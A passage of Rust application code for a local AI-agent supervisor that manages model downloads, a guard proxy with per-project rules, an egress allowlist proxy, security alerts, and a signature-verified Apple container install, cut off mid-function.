    /// Stops all loaded/loading models and shuts down the local guarded API listener without
    /// exiting the app, so the server can be started again later from the Status tab or tray.
    pub async fn stop_server(&self) {
        let _lifecycle = self.server_lifecycle.lock().await;
        self.unload_model(None).await;
        if let Some(mut guard) = self.guard.lock().unwrap().take() {
            guard.stop();
        }
        if let Some(egress) = self.egress.lock().unwrap().take() {
            egress.stop();
        }
        self.usage_history.flush();
        // Let the Axum listener task finish dropping the TCP socket so an immediate restart
        // rebinds the configured port cleanly.
        tokio::time::sleep(Duration::from_millis(25)).await;
        self.bus.emit(AppEvent::ProxyStats);
        self.bus.emit(AppEvent::Status(self.status()));
    }

    /// Gives the guard every project's rules and per-project scoped API keys.
    pub fn sync_projects(&self) {
        let judge_ready = self.judge_installed().is_some() && self.judge_fits();
        let (rules, project_ids): (HashMap<String, ProjectRules>, Vec<String>) = {
            let settings = self.settings.lock().unwrap_or_else(|e| e.into_inner());
            let mut rules = HashMap::with_capacity(settings.projects.len());
            let mut ids = Vec::with_capacity(settings.projects.len());
            for p in &settings.projects {
                let judge = match p.judge {
                    ProjectJudge::On => Some(true),
                    ProjectJudge::Off => Some(false),
                    ProjectJudge::Default
                        if p.approvals == superviser_core::project::Approvals::Never
                            && judge_ready =>
                    {
                        Some(true)
                    }
                    ProjectJudge::Default => None,
                };
                rules.insert(
                    p.id.clone(),
                    ProjectRules {
                        name: p.name.clone(),
                        allowed_hosts: p.allowed_hosts.clone(),
                        blocked_tools: p.blocked_tools(),
                        blocked_programs: p.blocked_programs.clone(),
                        hidden_paths: p.hidden_paths.clone(),
                        write_protected_paths: p.write_protected_paths.clone(),
                        judge,
                    },
                );
                ids.push(p.id.clone());
            }
            (rules, ids)
        };
        let mut project_keys = HashMap::with_capacity(project_ids.len());
        for pid in project_ids {
            match secrets::project_api_key(&self.paths, &pid) {
                Ok(key) => {
                    project_keys.insert(pid, key);
                }
                Err(e) => {
                    tracing::warn!("could not create project guard key for {pid}: {e:#}");
                }
            }
        }
        if let Some(guard) = self.guard.lock().unwrap_or_else(|e| e.into_inner()).as_ref() {
            guard.set_projects(rules);
            guard.set_project_keys(project_keys);
        }
        self.sync_egress_policy();
    }

    /// Starts (or ensures running) the host zero-MITM HTTP CONNECT egress proxy.
    pub async fn start_egress_proxy(self: &Arc<Self>) {
        if self.egress.lock().unwrap_or_else(|e| e.into_inner()).is_some() {
            self.sync_egress_policy();
            return;
        }
        let policy = self.build_egress_policy();
        let weak_app = Arc::downgrade(self);
        let hook = Arc::new(move |ev: superviser_guard::EgressEvent| {
            if ev.allowed {
                tracing::debug!(host = %ev.host, port = ev.port, "egress allowed");
                return;
            }
            tracing::warn!(host = %ev.host, port = ev.port, reason = %ev.reason, "egress blocked");
            if let Some(app) = weak_app.upgrade() {
                app.record_security_alert(
                    Verdict::Blocked,
                    "egress",
                    format!("{}:{}", ev.host, ev.port),
                    ev.reason,
                    None,
                    "egress-proxy",
                );
            }
        });
        match EgressServer::start(policy, Some(hook)).await {
            Ok(server) => {
                tracing::info!("egress proxy listening on {}", server.addr);
                #[cfg(unix)]
                if let Err(e) = server.start_unix(&self.paths.egress_socket()) {
                    tracing::warn!(
                        "egress socket {}: {e}",
                        self.paths.egress_socket().display()
                    );
                }
                *self.egress.lock().unwrap_or_else(|e| e.into_inner()) = Some(server);
            }
            Err(e) => {
                tracing::warn!("failed to start host egress proxy: {e}");
            }
        }
    }

    /// Current loopback URL of the host zero-MITM CONNECT egress proxy (`http://127.0.0.1:<port>`),
    /// if enabled in Settings and running.
    pub fn egress_proxy_url(&self) -> Option<String> {
        let enabled = self
            .settings
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .egress_proxy_enabled;
        if !enabled {
            return None;
        }
        self.egress
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .as_ref()
            .map(EgressServer::proxy_url)
    }

    /// Builds the combined host egress proxy policy from Settings and all projects' `allowed_hosts`.
    pub fn build_egress_policy(&self) -> EgressPolicy {
        let (proxy_enabled, mode, allow_registries, extra_hosts) = {
            let s = self.settings.lock().unwrap_or_else(|e| e.into_inner());
            let mode = if s.egress_strict_allowlist {
                EgressMode::StrictAllowlist
            } else {
                EgressMode::BlockTelemetryOnly
            };
            let mut extra = Vec::new();
            for p in &s.projects {
                extra.extend(p.allowed_hosts.iter().cloned());
            }
            (
                s.egress_proxy_enabled,
                mode,
                s.egress_allow_package_registries,
                extra,
            )
        };
        if !proxy_enabled {
            // Keep SSRF loopback/private-IP protection active for Linux VM socket relays while
            // letting all public hosts pass through when the user disables egress filtering.
            let mut passthrough = EgressPolicy::build(&[], &[], EgressMode::BlockTelemetryOnly, false);
            passthrough.blocked_hosts.clear();
            return passthrough;
        }
        let all_providers: Vec<&str> = SubscriptionProvider::ALL.iter().map(|p| p.id()).collect();
        EgressPolicy::build(&all_providers, &extra_hosts, mode, allow_registries)
    }

    /// Pushes the latest egress domain policy to the live [`EgressServer`].
    pub fn sync_egress_policy(&self) {
        let policy = self.build_egress_policy();
        if let Some(egress) = self.egress.lock().unwrap_or_else(|e| e.into_inner()).as_ref() {
            egress.update_policy(policy);
        }
    }

    /// Records a host-level security/privacy event (e.g. blocked egress domain, harness binary
    /// SHA-256 drift, or `mac_compiler` request) into the Safety feed.
    pub fn record_security_alert(
        &self,
        verdict: Verdict,
        tool: &str,
        summary: String,
        reason: String,
        project: Option<String>,
        model: &str,
    ) {
        let time = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .map_or(0.0, |d| d.as_secs_f64());
        let event = CallEvent {
            time,
            verdict,
            tool: tool.to_string(),
            summary,
            reason: Some(reason),
            signals: Vec::new(),
            judge: None,
            model: model.to_string(),
            journal_id: None,
            project,
        };
        self.record_event(&event);
        self.bus.emit(AppEvent::GuardCall(event));
    }

    /// Current in-app Apple `container` installation status.
    pub fn container_install_status(&self) -> ContainerInstallStatus {
        self.container_install_status
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .clone()
    }

    fn set_container_install_status(&self, status: ContainerInstallStatus) {
        *self
            .container_install_status
            .lock()
            .unwrap_or_else(|e| e.into_inner()) = status;
        self.bus.emit(AppEvent::Projects);
    }

    /// Starts the 1-click in-app Apple `container` download, Apple signature verification
    /// (`pkgutil --check-signature`), macOS Installer launch, and automatic post-install
    /// `container system start --enable-kernel-install` bootstrap.
    ///
    /// Safe to call from UI threads; spawns on the active Tokio runtime when called from an
    /// async context, or accepts a handle via [`Self::start_container_install_on`].
    pub fn start_container_install_on(
        self: &Arc<Self>,
        handle: &tokio::runtime::Handle,
    ) -> anyhow::Result<()> {
        if sandbox::container::find_container_binary().is_some() {
            self.set_container_install_status(ContainerInstallStatus::Ready);
            return Ok(());
        }
        anyhow::ensure!(
            sandbox::container::can_auto_install(),
            "Linux VM requires an Apple silicon Mac running macOS 26 or later."
        );
        {
            let mut slot = self
                .container_install_status
                .lock()
                .unwrap_or_else(|e| e.into_inner());
            if slot.is_active() {
                return Ok(());
            }
            *slot = ContainerInstallStatus::Downloading {
                downloaded: 0,
                total: None,
            };
        }
        self.bus.emit(AppEvent::Projects);

        let app = Arc::clone(self);
        handle.spawn(async move {
            let progress_app = Arc::clone(&app);
            let last_emit = Arc::new(Mutex::new(Instant::now() - Duration::from_secs(1)));
            let download_res = sandbox::container::download_and_verify_installer(
                &app.paths,
                move |downloaded, total| {
                    let mut last = last_emit.lock().unwrap_or_else(|e| e.into_inner());
                    let is_done = total.is_some_and(|t| downloaded >= t);
                    if is_done || last.elapsed() >= Duration::from_millis(180) {
                        *last = Instant::now();
                        drop(last);
                        if is_done {
                            progress_app.set_container_install_status(
                                ContainerInstallStatus::Verifying,
                            );
                        } else {
                            progress_app.set_container_install_status(
                                ContainerInstallStatus::Downloading { downloaded, total },
                            );
                        }
                    }
                },
            )
            .await;

            let (version, pkg_path) = match download_res {
                Ok(v) => v,
                Err(e) => {
                    tracing::warn!("Apple container installer download/verification failed: {e:#}");
                    app.set_container_install_status(ContainerInstallStatus::Failed {
                        error: format!("{e:#}"),
                    });
                    return;
                }
            };

            let pkg_for_open = pkg_path.clone();
            let open_res = tokio::task::spawn_blocking(move || {
                sandbox::container::open_installer_pkg(&pkg_for_open)
            })
            .await
            .unwrap_or_else(|e| Err(anyhow::anyhow!("installer launch panicked: {e}")));
            if let Err(e) = open_res {
                let _ = std::fs::remove_file(&pkg_path);
                app.set_container_install_status(ContainerInstallStatus::Failed {
                    error: format!("{e:#}"),
                });
                return;
            }

            app.set_container_install_status(ContainerInstallStatus::WaitingForInstaller {
                version,
            });

            // Poll for `/usr/local/bin/container` to appear after the user completes Installer.app
            // (up to 10 minutes), then automatically start the system service & fetch Linux kernel.
            let deadline = Instant::now() + Duration::from_secs(10 * 60);
            let mut detected = false;
            while Instant::now() < deadline {
                tokio::time::sleep(Duration::from_secs(2)).await;
                if sandbox::container::find_container_binary().is_some() {
                    detected = true;
                    break;
                }
            }
            if !detected {
                app.set_container_install_status(ContainerInstallStatus::Idle);
                return;
            }

            app.set_container_install_status(ContainerInstallStatus::Initializing);
            let boot_res = tokio::task::spawn_blocking(
                sandbox::container::bootstrap_system_after_install,
            )
            .await
            .unwrap_or_else(|e| Err(anyhow::anyhow!("bootstrap worker panicked: {e}")));
            let _ = std::fs::remove_file(&pkg_path);

            match boot_res {
                Ok(()) => {
                    app.set_container_install_status(ContainerInstallStatus::Ready);
                }
                Err(e) => {
                    tracing::warn!("Apple container post-install bootstrap failed: {e:#}");
                    app.set_container_install_status(ContainerInstallStatus::Failed {
                        error: format!(
                            "Installed, but `container system start` failed: {e:#}"
                        ),
                    });
                }
            }
        });
        Ok(())
    }

    /// Snapshot of global harness privacy & egress settings.
    pub fn harness_privacy_settings(&self) -> (bool, bool, bool, bool, bool) {
        let s = self.settings.lock().unwrap_or_else(|e| e.into_inner());
        (
            s.disable_harness_telemetry,
            s.egress_proxy_enabled,
            s.egress_strict_allowlist,
            s.egress_allow_package_registries,
            s.alert_on_harness_binary_drift,
        )
    }

    /// Updates global harness privacy & egress settings, persists `settings.json`, updates the
    /// live egress proxy policy, and stops idle subscription engines so new env flags take effect.
    pub fn set_harness_privacy_settings(
        &self,
        disable_harness_telemetry: bool,
        egress_proxy_enabled: bool,
        egress_strict_allowlist: bool,
        egress_allow_package_registries: bool,
        alert_on_harness_binary_drift: bool,
    ) -> anyhow::Result<()> {
        let env_changed = {
            let mut s = self.settings.lock().unwrap_or_else(|e| e.into_inner());
            let env_changed = s.disable_harness_telemetry != disable_harness_telemetry
                || s.egress_proxy_enabled != egress_proxy_enabled;
            s.disable_harness_telemetry = disable_harness_telemetry;
            s.egress_proxy_enabled = egress_proxy_enabled;
            s.egress_strict_allowlist = egress_strict_allowlist;
            s.egress_allow_package_registries = egress_allow_package_registries;
            s.alert_on_harness_binary_drift = alert_on_harness_binary_drift;
            env_changed
        };
        self.save_settings()?;
        self.sync_egress_policy();
        if env_changed {
            for &backend in crate::acp::AcpBackend::ALL {
                if backend.is_subscription() {
                    self.engines.stop_idle_backend(backend);
                }
            }
        }
        Ok(())
    }

    pub fn guard_url(&self) -> Option<String> {
        self.guard.lock().unwrap().as_ref().map(|g| format!("http://{}/v1", g.addr))
    }

    /// URL of the guard's built-in stateless Streamable HTTP MCP endpoint for offline knowledge
    /// and agent guide packs (`/knowledge/mcp` or `/projects/<id>/knowledge/mcp`).
    pub fn knowledge_mcp_url(&self, project_id: Option<&str>, in_linux_vm: bool) -> Option<String> {
        let base = if in_linux_vm {
            "http://127.0.0.1:8787".to_string()
        } else {
            self.guard_url()?.trim_end_matches("/v1").to_string()
        };
        match project_id {
            Some(pid) => Some(format!("{base}/projects/{pid}/knowledge/mcp")),
            None => Some(format!("{base}/knowledge/mcp")),
        }
    }

    /// URL of the guard's built-in stateless Streamable HTTP MCP endpoint for host-side PR
    /// watching and gated CI/merge tools (`/projects/<id>/pr/mcp`).
    pub fn pr_mcp_url(
        &self,
        project_id: &str,
        backend: Option<&str>,
        session_id: Option<&str>,
        in_linux_vm: bool,
    ) -> Option<String> {
        fn encode_query_component(raw: &str) -> String {
            let mut out = String::with_capacity(raw.len());
            for b in raw.bytes() {
                if b.is_ascii_alphanumeric() || matches!(b, b'-' | b'.' | b'_' | b'~') {
                    out.push(b as char);
                } else {
                    out.push_str(&format!("%{b:02X}"));
                }
            }
            out
        }
        let base = if in_linux_vm {
            "http://127.0.0.1:8787".to_string()
        } else {
            self.guard_url()?.trim_end_matches("/v1").to_string()
        };
        let mut url = format!("{base}/projects/{project_id}/pr/mcp");
        let mut params = Vec::new();
        if let Some(b) = backend.filter(|s| !s.is_empty()) {
            params.push(format!("backend={}", encode_query_component(b)));
        }
        if let Some(s) = session_id.filter(|s| !s.is_empty()) {
            params.push(format!("session={}", encode_query_component(s)));
        }
        if !params.is_empty() {
            url.push('?');
            url.push_str(&params.join("&"));
        }
        Some(url)
    }

    /// URL of the guard's built-in stateless Streamable HTTP MCP endpoint for inter-thread
    /// reading, messaging, and creation (`/projects/<id>/threads/mcp`).
    pub fn threads_mcp_url(
        &self,
        project_id: &str,
        backend: Option<&str>,
        session_id: Option<&str>,
        in_linux_vm: bool,
    ) -> Option<String> {
        let base_url = self.pr_mcp_url(project_id, backend, session_id, in_linux_vm)?;
        Some(base_url.replacen("/pr/mcp", "/threads/mcp", 1))
    }

    /// URL of the guard's built-in stateless Streamable HTTP MCP endpoint for scheduled
    /// automations (`/projects/<id>/automations/mcp`).
    pub fn automations_mcp_url(
        &self,
        project_id: &str,
        backend: Option<&str>,
        session_id: Option<&str>,
        in_linux_vm: bool,
    ) -> Option<String> {
        let base_url = self.pr_mcp_url(project_id, backend, session_id, in_linux_vm)?;
        Some(base_url.replacen("/pr/mcp", "/automations/mcp", 1))
    }

    /// URL of the guard's built-in stateless Streamable HTTP MCP endpoint for the active OS's
    /// native host compiler tool (`mac_compiler` on macOS, `windows_compiler` on Windows) at
    /// `/projects/<id>/host-build/mcp`, available on Develop projects with commands enabled.
    pub fn host_build_mcp_url(
        &self,
        project_id: &str,
        backend: Option<&str>,
        session_id: Option<&str>,
        in_linux_vm: bool,
    ) -> Option<String> {
        crate::host_build::host_compiler_tool_name()?;
        let proj = self.project(project_id)?;
        if proj.prefers_desk_mode() || !proj.allows("commands") {
            return None;
        }
        let base_url = self.pr_mcp_url(project_id, backend, session_id, in_linux_vm)?;
        Some(base_url.replacen("/pr/mcp", "/host-build/mcp", 1))
    }

    /// Configured default agents for workflow roles (`Code`, `Review`, `Plan`).
    pub fn agent_roles(&self) -> crate::threads::AgentRolesConfig {
        self.settings.lock().unwrap().agent_roles.clone()
    }

    /// Updates the default agent target for one workflow role (`Code`, `Review`, or `Plan`).
    pub fn set_agent_role(
        &self,
        role: crate::threads::AgentRole,
        target: crate::threads::AgentRoleTarget,
    ) -> anyhow::Result<()> {
        {
            let mut s = self.settings.lock().unwrap();
            *s.agent_roles.get_mut(role) = target;
        }
        self.save_settings()?;
        self.bus.emit(AppEvent::Providers);
        Ok(())
    }

    /// Updates global PR watch defaults (fix thread target, merge strategy, retry limit).
    pub fn set_pr_watch_defaults(
        &self,
        fix_target: crate::pr_watch::PrFixTarget,
        merge_method: crate::git::PrMergeMethod,
        max_fix_attempts: u32,
    ) -> anyhow::Result<()> {
        {
            let mut s = self.settings.lock().unwrap();
            s.pr_watch_default_fix_target = fix_target;
            s.pr_watch_default_merge_method = merge_method;
            s.pr_watch_default_max_fix_attempts = max_fix_attempts.clamp(1, 10);
        }
        self.save_settings()
    }

    /// Updates opt-in OS desktop notification settings for watched PR events.
    pub fn set_pr_notification_settings(
        &self,
        enabled: bool,
        when_unfocused: bool,
        in_other_thread: bool,
    ) -> anyhow::Result<()> {
        {
            let mut s = self.settings.lock().unwrap();
            s.pr_system_notifications = enabled;
            s.pr_notify_when_unfocused = when_unfocused;
            s.pr_notify_in_other_thread = in_other_thread;
        }
        self.save_settings()
    }

    /// Snapshot of live HTTP guard proxy connection data and statistics.
    pub fn proxy_stats(&self) -> Option<ProxyStatsSnapshot> {
        self.guard.lock().unwrap().as_ref().map(GuardServer::stats)
    }

    /// Resets accumulated HTTP guard proxy statistics (preserving uptime and in-flight requests).
    pub fn reset_proxy_stats(&self) {
        if let Some(guard) = self.guard.lock().unwrap().as_ref() {
            guard.reset_stats();
        }
        *self.guard_totals.lock().unwrap() = GuardTotals::default();
        self.bus.emit(AppEvent::ProxyStats);
    }

    /// Cumulative guard tool-call verdict totals for the current session.
    pub fn guard_totals(&self) -> GuardTotals {
        *self.guard_totals.lock().unwrap()
    }

    /// Persistent daily local usage summary over `period`.
    pub fn usage_summary(
        &self,
        period: crate::usage_history::UsagePeriod,
    ) -> crate::usage_history::UsageSummary {
        self.usage_history.summary(period)
    }

    /// Persistent daily imported external usage summary (e.g. from T3 Code) over `period`.
    pub fn imported_usage_summary(
        &self,
        period: crate::usage_history::UsagePeriod,
    ) -> crate::usage_history::ImportedUsageSummary {
        self.usage_history.imported_summary(period)
    }

    /// Returns `(active_calls, idle_secs)` for a running model id.
    pub fn model_runtime_activity(&self, id: &str) -> (usize, Option<u64>) {
        let active = self.active_calls.lock().unwrap().get(id).copied().unwrap_or(0);
        let idle = self
            .last_activity
            .lock()
            .unwrap()
            .get(id)
            .map(|t| Instant::now().saturating_duration_since(*t).as_secs());
        (active, idle)
    }

    /// Runs an authenticated live probe (`GET /models`) against the local guard endpoint
    /// (optionally scoped to `project_id`) and measures round-trip latency.
    pub async fn probe_guard_health(
        &self,
        project_id: Option<&str>,
    ) -> Result<GuardProbeResult, String> {
        let base_url = self
            .connect_base_url(project_id)
            .ok_or_else(|| "Guard server is not running.".to_string())?;
        let api_key = secrets::local_api_key(&self.paths)
            .map_err(|e| format!("Could not read local API key: {e:#}"))?;
        let url = format!("{}/models", base_url.trim_end_matches('/'));
        let started = Instant::now();
        let resp = self
            .local_http_client()
            .get(&url)
            .timeout(Duration::from_secs(5))
            .bearer_auth(&api_key)
            .header(reqwest::header::USER_AGENT, "AgentSuperviser/probe")
            .send()
            .await
            .map_err(|e| format!("Connection failed: {e}"))?;
        let latency_ms = started.elapsed().as_millis() as u64;
        let status = resp.status().as_u16();
        let body = resp.text().await.unwrap_or_default();
        if !(200..300).contains(&status) {
            let detail = serde_json::from_str::<serde_json::Value>(&body)
                .ok()
                .and_then(|v| v["error"]["message"].as_str().map(str::to_string))
                .unwrap_or_else(|| format!("HTTP {status}"));
            return Err(format!("HTTP {status} ({latency_ms} ms): {detail}"));
        }
        let models: Vec<String> = serde_json::from_str::<serde_json::Value>(&body)
            .ok()
            .and_then(|v| v.get("data")?.as_array().cloned())
            .map(|arr| {
                arr.into_iter()
                    .filter_map(|m| m.get("id")?.as_str().map(str::to_string))
                    .collect()
            })
            .unwrap_or_default();
        Ok(GuardProbeResult {
            status,
            latency_ms,
            model_count: models.len(),
            models,
            url,
        })
    }

    pub fn record_event(&self, event: &CallEvent) {
        {
            let mut totals = self.guard_totals.lock().unwrap();
            totals.total = totals.total.saturating_add(1);
            match event.verdict {
                Verdict::Passed => totals.passed = totals.passed.saturating_add(1),
                Verdict::Suspicious => totals.suspicious = totals.suspicious.saturating_add(1),
                Verdict::Flagged => totals.flagged = totals.flagged.saturating_add(1),
                Verdict::Blocked => totals.blocked = totals.blocked.saturating_add(1),
            }
        }
        self.usage_history.record_guard_verdict(event.verdict);
        let mut events = self.events.lock().unwrap();
        events.push_front(event.clone());
        events.truncate(MAX_EVENTS);
    }

    /// Companion vision projector (`mmproj`) and Engram (`--ple`) files currently on disk for `model`.
    pub fn installed_companions(&self, model: &InstalledModel) -> InstalledCompanions {
        if model.model.format.is_mlx() {
            return InstalledCompanions::default();
        }
        let Some(entry) = model.entry_path() else {
            return InstalledCompanions::default();
        };
        let mmproj = runtime::find_companion_mmproj(&entry);
        let engram = if model.model.format.is_gguf()
            && (model.model.lazy_bytes > 0 || is_qwen4_model(&model.model))
        {
            runtime::find_companion_engram(&entry)
        } else {
            None
        };
        InstalledCompanions { mmproj, engram }
    }

    /// Queries Hugging Face for optional `mmproj` vision projectors and standalone `--ple` Engram
    /// precision upgrades published alongside an installed GGUF or Splash model.
    pub async fn fetch_companion_addons(&self, id: &str) -> anyhow::Result<CompanionAddons> {
        let model = self
            .find_installed(id)
            .with_context(|| format!("{id} is not installed"))?;
        anyhow::ensure!(
            !model.model.format.is_mlx(),
            "Add-on companion files apply to GGUF, Splash, and MoEShift models only."
        );
        anyhow::ensure!(!model.model.repo.is_empty(), "{} has no Hugging Face repository", model.model.name);
        let hub = Self::hub();
        let revision = if model.model.revision.is_empty() {
            hub.model_info(&model.model.repo).await?.sha
        } else {
            model.model.revision.clone()
        };
        let (mmprojs, engrams) = hub.companion_addons(&model.model.repo, &revision).await?;
        let engrams = if model.model.format.is_gguf() { engrams } else { Vec::new() };
        Ok(CompanionAddons { mmprojs, engrams })
    }

    /// Starts downloading an optional companion file (`mmproj` or standalone `--ple` Engram table)
    /// into an app-managed model's folder, emitting `AppEvent::Download` progress updates.
    pub fn start_download_companion(
        self: &Arc<Self>,
        model_id: &str,
        display_name: String,
        file: hub::RemoteFile,
    ) -> anyhow::Result<String> {
        let model = self
            .find_installed(model_id)
            .with_context(|| format!("{model_id} is not installed"))?;
        anyhow::ensure!(
            model.source == installed::Source::App,
            "Add-ons can only be downloaded into models managed by Agent Superviser."
        );
        let task_id = format!("{model_id}#{}", file.path);
        let prefix = format!("{model_id}#");
        let new_kind = companion_kind_for_path(&file.path);
        let cancel = Arc::new(AtomicBool::new(false));
        {
            let mut downloads = self.downloads.lock().unwrap();
            if downloads.contains_key(&task_id) {
                bail!("already downloading");
            }
            if new_kind != CompanionKind::Other
                && downloads.keys().any(|k| {
                    k.strip_prefix(&prefix)
                        .is_some_and(|rest| companion_kind_for_path(rest) == new_kind)
                })
            {
                let label = match new_kind {
                    CompanionKind::Mmproj => "a vision projector (mmproj)",
                    CompanionKind::Engram => "an Engram table",
                    CompanionKind::Other => "an add-on",
                };
                bail!("Already downloading {label} for this model.");
            }
            downloads.insert(task_id.clone(), cancel.clone());
        }
        let initial = DownloadEvent {
            id: task_id.clone(),
            name: display_name.clone(),
            needs: None,
            done: 0,
            total: file.size,
            finished: false,
            error: None,
            paused: false,
        };
        self.active_downloads.lock().unwrap().insert(task_id.clone(), initial.clone());
        self.bus.emit(AppEvent::Download(initial));

        let app = self.clone();
        let id_for_task = task_id.clone();
        tokio::spawn(async move {
            let _awake = Awake::hold();
            let dl_guard = DownloadCleanupGuard::new(app.clone(), id_for_task.clone());
            let mut last = Instant::now();
            let result = installed::install_companion_file(
                &Self::hub(),
                &app.paths,
                &model,
                &file,
                cancel,
                |p| {
                    if last.elapsed().as_millis() >= 250 || p.done == p.total {
                        last = Instant::now();
                        let ev = DownloadEvent {
                            id: id_for_task.clone(),
                            name: display_name.clone(),
                            needs: None,
                            done: p.done,
                            total: p.total,
                            finished: false,
                            error: None,
                            paused: false,
                        };
                        app.active_downloads.lock().unwrap_or_else(|e| e.into_inner()).insert(id_for_task.clone(), ev.clone());
                        app.bus.emit(AppEvent::Download(ev));
                    }
                },
            )
            .await;
            dl_guard.finish();
            let (finished, error) = match result {
                Ok(_) => {
                    app.bus.emit(AppEvent::Discovery);
                    (true, None)
                }
                Err(e) => (false, Some(format!("{e:#}"))),
            };
            app.bus.emit(AppEvent::Download(DownloadEvent {
                id: id_for_task,
                name: display_name,
                needs: None,
                done: if finished { file.size } else { 0 },
                total: file.size,
                finished,
                error,
                paused: false,
            }));
        });
        Ok(task_id)
    }

    /// Removes the companion vision projector (`mmproj`) from an app-managed model.
    pub fn remove_companion_mmproj(&self, id: &str) -> anyhow::Result<bool> {
        if self
            .models()
            .iter()
            .any(|m| m.id == id && !matches!(m.state, LoadState::Failed { .. }))
        {
            bail!("Unload the model before removing this add-on.");
        }
        let model = self
            .find_installed(id)
            .with_context(|| format!("{id} is not installed"))?;
        let Some(mmproj) = self.installed_companions(&model).mmproj else {
            return Ok(false);
        };
        let removed = installed::remove_companion_file(&self.paths, &model, &mmproj)?;
        if removed {
            self.bus.emit(AppEvent::Discovery);
        }
        Ok(removed)
    }

    /// Removes the companion standalone Engram table (`--ple`) from an app-managed model.
    pub fn remove_companion_engram(&self, id: &str) -> anyhow::Result<bool> {
        if self
            .models()
            .iter()
            .any(|m| m.id == id && !matches!(m.state, LoadState::Failed { .. }))
        {
            bail!("Unload the model before removing this add-on.");
        }
        let model = self
            .find_installed(id)
            .with_context(|| format!("{id} is not installed"))?;
        let Some(engram) = self.installed_companions(&model).engram else {
            return Ok(false);
        };
        let removed = installed::remove_companion_file(&self.paths, &model, &engram.path)?;
        if removed {
            self.bus.emit(AppEvent::Discovery);
        }
        Ok(removed)
    }

    /// Sets up a MoEShift model by reusing the already-downloaded GGUF shards of `source_id`
    /// (from Agent Superviser GGUF/Splash, LM Studio, Hugging Face cache, llama.cpp, or Ollama)
    /// without downloading weights from Hugging Face.
    pub fn enable_moeshift_from_local(
        self: &Arc<Self>,
        target: CatalogModel,
        source_id: &str,
    ) -> anyhow::Result<InstalledModel> {
        anyhow::ensure!(target.format.is_moeshift(), "target model must use MoEShift format");
        if !moeshift::is_supported_platform() {
            bail!("{}", moeshift::unsupported_reason());
        }
        let target_id = installed::model_id(&target);
        if self
            .models()
            .iter()
            .any(|m| m.id == target_id && !matches!(m.state, LoadState::Failed { .. }))
        {
            bail!("Unload the MoEShift model before updating its linked GGUF weights.");
        }
        let source = self
            .find_installed(source_id)
            .with_context(|| format!("{source_id} is not installed"))?;
        let installed_model = installed::install_moeshift_from_local(&self.paths, &target, &source)?;
        if moeshift::resolve_moeshift(Some(&self.paths)).is_none() {
            let warmup_app = self.clone();
            tokio::spawn(async move {
                match moeshift::install_managed_runtime_with_progress(&warmup_app.paths, |_, _| {}).await {
                    Ok(_) => {
                        warmup_app.bus.emit(AppEvent::Discovery);
                    }
                    Err(e) => {
                        tracing::debug!("background MoEShift runtime setup deferred until load: {e:#}");
                    }
                }
            });
        }
        self.invalidate_installed_cache();
        self.sync_available_models();
        self.bus.emit(AppEvent::Discovery);
        Ok(installed_model)
    }

    /// Starts downloading `model` on the current Tokio runtime and emits `AppEvent::Download` updates.
    pub fn start_download_model(self: &Arc<Self>, model: CatalogModel) -> anyhow::Result<String> {
        installed::validate_model(&model)?;
        if model.format.is_basalt() && !basalt::is_supported_platform() {
            bail!("{}", basalt::unsupported_reason());
        }
        if self.fit(&model).is_none() {
            bail!("This model is too large for this machine's memory.");
        }
        let existing = self.installed();
        if model.format.is_moeshift()
            && let Some(reuse) = installed::find_reusable_local_gguf(&model, &existing)
        {
            let source_id = reuse.source().id.clone();
            let inst = self.enable_moeshift_from_local(model, &source_id)?;
            return Ok(inst.id);
        }
        let id = installed::model_id(&model);
        let cancel = Arc::new(AtomicBool::new(false));
        {
            let mut downloads = self.downloads.lock().unwrap();
            if downloads.contains_key(&id) {
                bail!("already downloading");
            }
            downloads.insert(id.clone(), cancel.clone());
        }
        self.paused_downloads.remove(&id);
        self.mark_resumable(
            &id,
            crate::paused_downloads::ResumeKind::Model {
                model: Box::new(model.clone()),
            },
        );
        let needs = self.fit(&model).map(|fit| fit.required);
        let name = model.name.clone();
        let initial = DownloadEvent {
            id: id.clone(),
            name: name.clone(),
            needs,
            done: 0,
            total: model.total_download_size(),
            finished: false,
            error: None,
            paused: false,
        };
        self.active_downloads.lock().unwrap().insert(id.clone(), initial.clone());
        self.bus.emit(AppEvent::Download(initial));

        let app = self.clone();
        let task_id = id.clone();
        // Proactively warm up the isolated MLX runtime in the background while an MLX model
        // downloads so it is already ready when the user opens a chat or loads the model.
        if model.format.is_mlx()
            && mlx::is_supported_platform()
            && mlx::find_mlx_runtime(&app.paths).is_none()
        {
            let warmup_app = self.clone();
            tokio::spawn(async move {
                match mlx::install_managed_runtime(&warmup_app.paths).await {
                    Ok(_) => {
                        warmup_app.bus.emit(AppEvent::Discovery);
                    }
                    Err(e) => {
                        tracing::debug!("background MLX runtime setup deferred until load: {e:#}");
                    }
                }
            });
        }
        // Proactively download Splash on demand in the background when the user picks a Splash model.
        if model.format.is_splash()
            && splash::is_supported_platform()
            && splash::resolve_splash(Some(&app.paths)).is_none()
        {
            let warmup_app = self.clone();
            tokio::spawn(async move {
                match splash::install_managed_runtime_with_progress(&warmup_app.paths, |_, _| {}).await {
                    Ok(_) => {
                        warmup_app.bus.emit(AppEvent::Discovery);
                    }
                    Err(e) => {
                        tracing::debug!("background Splash runtime download deferred until load: {e:#}");
                    }
                }
            });
        }
        // Proactively build/install MoEShift in the background when the user picks a MoEShift model.
        if model.format.is_moeshift()
            && moeshift::is_supported_platform()
            && moeshift::resolve_moeshift(Some(&app.paths)).is_none()
        {
            let warmup_app = self.clone();
            tokio::spawn(async move {
                match moeshift::install_managed_runtime_with_progress(&warmup_app.paths, |_, _| {}).await {
                    Ok(_) => {
                        warmup_app.bus.emit(AppEvent::Discovery);
                    }
                    Err(e) => {
                        tracing::debug!("background MoEShift runtime setup deferred until load: {e:#}");
                    }
                }
            });
        }
        // Proactively download & provision Basalt in the background when the user picks a Basalt model.
        if model.format.is_basalt()
            && basalt::is_supported_platform()
            && basalt::resolve_basalt(Some(&app.paths)).is_none()
        {
            let warmup_app = self.clone();
            tokio::spawn(async move {
                match basalt::install_managed_runtime_with_progress(&warmup_app.paths, |_, _| {}).await {
                    Ok(_) => {
                        warmup_app.bus.emit(AppEvent::Discovery);
                    }
                    Err(e) => {
                        tracing::debug!("background Basalt runtime download deferred until load: {e:#}");
                    }
                }
            });
        }
        tokio::spawn(async move {
            let _awake = Awake::hold();
            let dl_guard = DownloadCleanupGuard::new(app.clone(), task_id.clone());
            let mut last = Instant::now();
            let result = installed::install_with_existing(
                &Self::hub(),
